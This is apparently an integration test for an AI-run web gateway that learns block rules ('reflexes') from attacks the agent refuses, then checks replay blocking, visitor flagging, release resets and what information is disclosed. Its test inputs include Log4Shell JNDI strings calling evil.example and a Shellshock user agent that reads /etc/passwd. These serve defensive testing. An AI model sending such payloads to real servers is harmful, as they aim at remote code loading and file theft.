// Reflexes end to end, on a throwaway instance (gateway + worker in this process, the mock engine
// in place of the model): the first Log4Shell probe is read by the agent and teaches the gateway a
// reflex; the replays, from other addresses and browsers, are turned away without a model run;
// whoever keeps at it is flagged; a match another site's page could have made isn't held against
// the visitor; a reserved name a script retries is refused by the reflex while ordinary sign-ups
// go through; the backtest and a run that didn't refuse keep bad reflexes out; a visitor who may
// get a decoy still gets the model; a new release, or the owner, stops a reflex; /info, the
// Activity panel and the ops agent say what happened, never what a reflex matches.
import assert from "node:assert/strict";
import { randomBytes } from "node:crypto";
import { copyFileSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { DatabaseSync } from "node:sqlite";
import { after, before, describe, it } from "node:test";

// Without SQLite's authorizer (Node 24) the app refuses every agent query.
const supported = typeof (DatabaseSync.prototype as unknown as { setAuthorizer?: unknown }).setAuthorizer === "function";

const dir = mkdtempSync(path.join(tmpdir(), "reflex-it-"));
const port = 21000 + Math.floor(Math.random() * 20000);
// A copy of site/ whose APP.md a test can change: a new release. The rest is shared.
const REPO_SITE = path.resolve(import.meta.dirname, "../site");
const SITE = path.join(dir, "site");
mkdirSync(SITE);
for (const f of ["APP.md", "app.json", "models.json", "bff.js"]) copyFileSync(path.join(REPO_SITE, f), path.join(SITE, f));
for (const d of ["public", "quiz", "migrations"]) symlinkSync(path.join(REPO_SITE, d), path.join(SITE, d));
Object.assign(process.env, {
  IA_ENGINE: "mock", IA_PORT: String(port), IA_HOST: "127.0.0.1", IA_DATA_DIR: path.join(dir, "data"), IA_SITE_DIR: SITE,
  IA_EDGE: "0", IA_OBS_UDP_PORT: "0", IA_EDGE_SYNC_URL: "http://127.0.0.1:9/x", IA_NGINX_STATUS_URL: "", IA_OPS_INTERVAL_S: "0",
  IA_CLIENT_SALT: randomBytes(16).toString("hex"), IA_LOG_LEVEL: "error", IA_CONCURRENCY: "4", IA_TRAFFIC: "0", IA_SPARES: "0",
});

const { config } = await import("../src/config.ts");
const { openDb } = await import("../src/db.ts");
const { createGateway } = await import("../src/gateway.ts");
const { AppStore } = await import("../src/store.ts");
const { Worker } = await import("../src/worker.ts");
const { MockEngine, quiz, parseRequest } = await import("../src/engine/mock.ts");
const { liveRelease } = await import("../src/releases.ts");
const { retireReflex } = await import("../src/reflex.ts");

const RUN = randomBytes(2).toString("hex");
const LOG4J = (n: string | number) => `\${jndi:ldap://evil.example/${n}}`;

// The quiz as the mock plays it, plus agents that ask for reflexes they shouldn't get: the shape
// of every sign-up's body, a prefix an ordinary player's name has, and one on a run that answers
// 200. The ops agent's message is kept, to see what it is told.
let opsMessage = "";
const tried: { shape?: { error?: string }; broad?: { error?: string }; ok200?: { ok?: boolean } } = {};
const engine = new MockEngine(async (p) => {
  if (p.profile.kind === "ops") {
    opsMessage = p.message;
    return { healthy: true, summary: "test", actions: [] };
  }
  const r = parseRequest(p.message);
  if (r.path === "/api/teach-200") {
    tried.ok200 = await p.call("learn_reflex", { where: "header:user-agent", op: "prefix", value: "teacher/200", reply: "No.", why: "a run that then answers 200" });
    return { status: 200, content_type: "application/json", body: "{}", cache: "none" };
  }
  if (r.path === "/api/register" && (r.body ?? "").includes('"player_tb')) {
    tried.shape = await p.call("learn_reflex", { where: "body", op: "contains", value: '"username":"', reply: "No.", why: "far too broad: every sign-up has this" });
    tried.broad = await p.call("learn_reflex", { where: "body:username", op: "prefix", value: "player_", reply: "No.", why: "too broad: an ordinary player's name starts like this" });
    return { status: 422, content_type: "application/json", body: JSON.stringify({ error: "No." }), cache: "none" };
  }
  return quiz(p);
});

const base = `http://127.0.0.1:${port}`;
interface Who {
  ip?: string; // none: from this machine, i.e. the site's owner
  ua?: string;
  session?: string;
}
const send = async (method: string, p: string, o: Who & { headers?: Record<string, string>; body?: unknown } = {}) => {
  const headers: Record<string, string> = { "user-agent": o.ua ?? "Mozilla/5.0 (test)", "content-type": "application/json", prefer: "wait=30", ...(o.headers ?? {}) };
  if (o.ip) headers["x-real-ip"] = o.ip;
  if (o.session) headers["x-ia-session"] = o.session;
  const res = await fetch(base + p, { method, headers, body: o.body === undefined ? undefined : JSON.stringify(o.body) });
  const text = await res.text();
  let json: any = null;
  try {
    json = JSON.parse(text);
  } catch {}
  return { status: res.status, headers: res.headers, via: res.headers.get("x-ia-path"), text, json };
};

describe("reflexes on a running instance", { skip: !supported && "needs Node 24 (SQLite authorizer)" }, () => {
  let db: InstanceType<typeof DatabaseSync>;
  let store: Awaited<ReturnType<typeof AppStore.open>>;
  let gw: ReturnType<typeof createGateway>;
  let worker: InstanceType<typeof Worker>;

  before(async () => {
    db = openDb(config.dataDir);
    store = await AppStore.open(config.dataDir, config.siteDir, db);
    worker = new Worker(db, store, config, engine);
    worker.start();
    gw = createGateway({ db, store, cfg: config });
    await new Promise<void>((r) => gw.server.listen(port, "127.0.0.1", r));
  });
  after(async () => {
    await gw.close();
    await worker.stop(2_000);
    db.close();
    rmSync(dir, { recursive: true, force: true });
  });

  const jobs = () => (db.prepare("SELECT COUNT(*) AS n FROM jobs WHERE kind = 'http'").get() as { n: number }).n;
  const reflexes = () => db.prepare("SELECT id, route, field, op, value, status, reply, hits, release FROM reflexes ORDER BY id").all() as { id: number; route: string; field: string; op: string; value: string; status: number; reply: string; hits: number; release: string }[];
  const lastJob = (p: string) => db.prepare("SELECT id, request, trace FROM jobs WHERE json_extract(request, '$.path') = ? ORDER BY created_at DESC LIMIT 1").get(p) as { id: string; request: string; trace: string };
  const flagsOf = (p: string) => (JSON.parse(lastJob(p).request).access?.alert?.visitor ?? []) as string[];
  let log4j = 0; // the reflex the first probe teaches

  it("the first Log4Shell probe is read by the agent and teaches a reflex; the replays never reach a model", async () => {
    const before = jobs();
    const first = await send("GET", "/api/actuator/env", { ip: "198.51.100.1", ua: LOG4J("first") });
    assert.deepEqual([first.status, first.via, first.json], [404, "agent", { error: "Not found" }]);
    assert.equal(jobs(), before + 1);
    const rx = reflexes();
    assert.deepEqual(rx.map((r) => [r.route, r.field, r.op, r.value, r.status, r.reply]), [["* /api/*", "header:user-agent", "contains", "${jndi:", 404, "Not found"]]);
    log4j = rx[0].id;
    assert.equal(rx[0].release, liveRelease(db)!.release);
    const step = (JSON.parse(lastJob("/api/actuator/env").trace) as { kind: string; learned?: boolean }[]).find((s) => s.kind === "reflex");
    assert.equal(step?.learned, true);
    gw.refresh();
    // five other addresses and scanners, the same payload in their user agents
    for (let i = 0; i < 5; i++) {
      const t0 = performance.now();
      const r = await send("GET", `/api/p${i}?id=${i}`, { ip: `198.51.100.${10 + i}`, ua: LOG4J(i) });
      const ms = performance.now() - t0;
      assert.deepEqual([r.status, r.via, r.headers.get("x-ia-reflex"), r.json], [404, "reflex", String(log4j), { error: "Not found" }]);
      assert.equal(r.headers.get("cache-control"), "no-store");
      assert.ok(ms < 1000, `answered in ${ms} ms`);
    }
    assert.equal(jobs(), before + 1, "not one more model run");
    gw.refresh(); // hits are written back once a second
    assert.equal(reflexes()[0].hits, 5);
  });

  it("whoever keeps sending it is flagged: their next request that reaches the agent is one level up", async () => {
    const who = { ip: "198.51.100.20", ua: LOG4J("again") };
    for (const p of ["/api/a1", "/api/a2"]) assert.equal((await send("GET", p, who)).via, "reflex");
    const r = await send("POST", "/api/register", { ...who, body: { username: `flagged_${RUN}`, password: "longenough1" } });
    assert.equal(r.via, "agent");
    assert.ok(flagsOf("/api/register").some((f) => /2 requests matching an attack the agent had already turned down/.test(f)), JSON.stringify(flagsOf("/api/register")));
  });

  it("a match another site's page could have made the browser send is turned away, but not held against the visitor", async () => {
    const q = (n: string) => `/api/search?q=${encodeURIComponent(LOG4J(n))}`;
    const teacher = await send("GET", q("q0"), { ip: "198.51.100.30", ua: "Mozilla/5.0 (teacher)" });
    assert.equal(teacher.via, "agent");
    assert.ok(reflexes().some((r) => r.field === "query:q" && r.value === "${jndi:"), "learned from the query, where the payload was");
    gw.refresh();
    const victim = { ip: "198.51.100.31", ua: "Mozilla/5.0 (victim)", headers: { "sec-fetch-site": "cross-site" } };
    for (const n of ["q1", "q2", "q3"]) assert.equal((await send("GET", q(n), victim)).via, "reflex");
    const r = await send("POST", "/api/register", { ip: victim.ip, ua: victim.ua, body: { username: `victim_${RUN}`, password: "longenough1" } });
    assert.equal(r.status, 201);
    assert.deepEqual(flagsOf("/api/register"), [], "three refusals, none of them held against them");
  });

  it("a reserved name: the agent turns it down once, the reflex turns down the script's retries, ordinary sign-ups go through", async () => {
    const name = `admin_${RUN}`;
    const first = await send("POST", "/api/register", { ip: "198.51.100.40", ua: "Mozilla/5.0 (s1)", body: { username: name, password: "longenough1" } });
    assert.deepEqual([first.status, first.via], [422, "agent"]);
    gw.refresh();
    const before = jobs();
    for (let i = 0; i < 3; i++) {
      const r = await send("POST", "/api/register", { ip: `198.51.100.${41 + i}`, ua: `Mozilla/5.0 (s${i + 2})`, body: { username: name.toUpperCase(), password: "longenough1" } });
      assert.deepEqual([r.status, r.via, r.json], [422, "reflex", { error: "That name is reserved. Pick another." }]);
    }
    assert.equal(jobs(), before);
    const plain = await send("POST", "/api/register", { ip: "198.51.100.45", ua: "Mozilla/5.0 (plain)", body: { username: `plain_${RUN}`, password: "longenough1" } });
    assert.deepEqual([plain.status, plain.via], [201, "agent"]);
  });

  it("a reflex that would turn away an ordinary sign-up is refused, and so is one from a run that didn't refuse", async () => {
    const ordinary = await send("POST", "/api/register", { ip: "198.51.100.49", ua: "Mozilla/5.0 (player)", body: { username: `player_${RUN}`, password: "longenough1" } });
    assert.equal(ordinary.status, 201);
    const n = reflexes().length;
    const r = await send("POST", "/api/register", { ip: "198.51.100.50", ua: "Mozilla/5.0 (broad)", body: { username: `player_tb${RUN}`, password: "longenough1" } });
    assert.equal(r.status, 422);
    assert.match(tried.shape?.error ?? "", /spans the body's keys or punctuation/);
    assert.match(tried.broad?.error ?? "", /would turn away requests on this route that were answered normally/);
    assert.doesNotMatch(tried.broad?.error ?? "", /\d+ of/, "yes or no, never how many");
    const ok = await send("GET", "/api/teach-200", { ip: "198.51.100.51", ua: "teacher/200 (test)" });
    assert.equal(ok.status, 200);
    assert.equal(tried.ok200?.ok, true, "the tool accepted it: the run hadn't answered yet");
    const step = (JSON.parse(lastJob("/api/teach-200").trace) as { kind: string; learned?: boolean; why_not?: string }[]).find((s) => s.kind === "reflex");
    assert.equal(step?.learned, false);
    assert.match(step?.why_not ?? "", /answered 200: a reflex is learned only from a refusal/);
    assert.equal(reflexes().length, n, "neither was learned");
  });

  it("a flagged scanner's match is turned away too, without a run; its other requests can still get a decoy", async () => {
    const prober = { ip: "198.51.100.60", ua: LOG4J("prober") };
    for (const p of ["/.env", "/wp-login.php"]) await send("GET", p, prober); // a scanner first: flagged, so it may get a decoy
    const before = jobs();
    const r = await send("GET", "/api/admin/config", prober);
    assert.deepEqual([r.status, r.via, r.json], [404, "reflex", { error: "Not found" }]);
    assert.equal(jobs(), before);
    // the same scanner without the payload: the model, and a decoy
    const plain = { ip: prober.ip, ua: "python-requests/2.31.0" };
    for (const p of ["/.env", "/wp-login.php"]) await send("GET", p, plain);
    const d = await send("GET", "/api/admin/config", plain);
    assert.deepEqual([d.status, d.via], [200, "agent"]);
    assert.match(d.text, /admin_token/);
  });

  it("/info says how many and how fast, never what or who; the owner sees what", async () => {
    await new Promise((r) => setTimeout(r, 1100)); // hits written back
    const pub = await send("GET", "/_ia/info/reflexes", { ip: "203.0.113.70" });
    assert.equal(pub.json.admin, false);
    assert.doesNotMatch(pub.text, /jndi|admin_|198\.51\.100/i);
    assert.ok(pub.json.hits_24h >= 13, `hits_24h ${pub.json.hits_24h}`);
    assert.ok(pub.json.live >= 3);
    assert.equal(typeof pub.json.reaction.reflex_ms, "number");
    assert.ok(pub.json.reaction.reflex_ms < 100, `${pub.json.reaction.reflex_ms} ms`);
    const own = await send("GET", "/_ia/info/reflexes");
    assert.equal(own.json.admin, true);
    assert.ok(own.json.list.some((x: { value?: string }) => x.value === "${jndi:"));
  });

  it("the visitor's own Activity panel shows a reflex turned their request away", async () => {
    const me = { ip: "198.51.100.70", ua: LOG4J("panel"), session: randomBytes(16).toString("hex") };
    assert.equal((await send("GET", "/api/x1", me)).via, "reflex");
    const a = await send("GET", "/_ia/activity", me);
    const item = a.json.items.find((x: { path: string }) => x.path === "/api/x1");
    assert.deepEqual([item?.handled_by, item?.status], ["reflex", 404]);
  });

  it("whoever taught a reflex sees that it was learned, never what it matches", async () => {
    const me = { ip: "198.51.100.71", ua: "() { :; }; /bin/cat /etc/passwd", session: randomBytes(16).toString("hex") };
    assert.equal((await send("GET", "/api/cgi-bin/status", me)).via, "agent");
    const own = await send("GET", "/_ia/activity", me);
    const trace = own.json.items.find((x: { path: string }) => x.path === "/api/cgi-bin/status")?.job?.trace as { kind: string; name?: string; args?: string; result?: string; where?: string; learned?: boolean }[];
    const tool = trace.find((s) => s.kind === "tool" && s.name === "learn_reflex");
    const step = trace.find((s) => s.kind === "reflex");
    assert.deepEqual([tool?.args, tool?.result, step?.learned, step?.where], ["", '{"ok":true}', true, ""]);
    assert.doesNotMatch(JSON.stringify(trace), /\(\) \{ :;/);
    // the owner sees all of it
    const owner = await send("GET", "/_ia/activity", { session: me.session });
    const full = owner.json.items.find((x: { path: string }) => x.path === "/api/cgi-bin/status")?.job?.trace as { kind: string; name?: string; args?: string }[];
    assert.match(full.find((s) => s.kind === "tool" && s.name === "learn_reflex")?.args ?? "", /\(\) \{ :;/);
  });

  it("on sign-up the reflex answers before the app's own code runs: no password check, no hashing", async () => {
    // too short a password: the app's own code would say so, if it ran first
    const r = await send("POST", "/api/register", { ip: "198.51.100.72", ua: "Mozilla/5.0 (s9)", body: { username: `admin_${RUN}`, password: "short" } });
    assert.deepEqual([r.status, r.via, r.json], [422, "reflex", { error: "That name is reserved. Pick another." }]);
  });

  it("the ops agent is told the counts and who is replaying, never what a reflex matches", async () => {
    const done = () => (db.prepare("SELECT COUNT(*) AS n FROM jobs WHERE kind = 'ops' AND state IN ('done','failed')").get() as { n: number }).n;
    const n0 = done();
    assert.ok(worker.scheduleOps());
    for (let i = 0; i < 200 && done() === n0; i++) await new Promise((r) => setTimeout(r, 20));
    assert.match(opsMessage, /<reflexes source="platform" note="counts only">/);
    assert.match(opsMessage, /"top_addresses_last_hour":\[\{"ip":"198\.51\.100\./);
    assert.doesNotMatch(opsMessage, /jndi|admin_/i);
  });

  it("the owner turns one off, and the next match goes to the agent again", async () => {
    assert.equal(retireReflex(db, log4j, "operator"), 1);
    gw.refresh();
    const r = await send("GET", "/api/after-off", { ip: "198.51.100.80", ua: LOG4J("off") });
    assert.equal(r.via, "agent");
    // ...which learns it again: the attack is still going
    assert.equal(reflexes().filter((x) => x.field === "header:user-agent" && x.value === "${jndi:").length, 2);
  });

  it("a new release stops the reflexes the old one learned: the model reads the attack again", async () => {
    const old = liveRelease(db)!.release;
    writeFileSync(path.join(SITE, "APP.md"), `${readFileSync(path.join(REPO_SITE, "APP.md"), "utf8")}\nA new release.\n`);
    await gw.reload();
    await worker.reload();
    for (let i = 0; i < 100 && (gw.serving() !== liveRelease(db)!.release || worker.serving !== liveRelease(db)!.release); i++) {
      gw.follow();
      worker.follow();
      await new Promise((r) => setTimeout(r, 20));
    }
    assert.notEqual(liveRelease(db)!.release, old);
    gw.refresh();
    const r = await send("GET", "/api/new-release", { ip: "198.51.100.90", ua: LOG4J("new") });
    assert.equal(r.via, "agent");
    assert.equal(reflexes().at(-1)!.release, liveRelease(db)!.release, "learned again, under the new release");
    gw.refresh();
    assert.equal((await send("GET", "/api/new-release-2", { ip: "198.51.100.91", ua: LOG4J("new2") })).via, "reflex");
  });
});
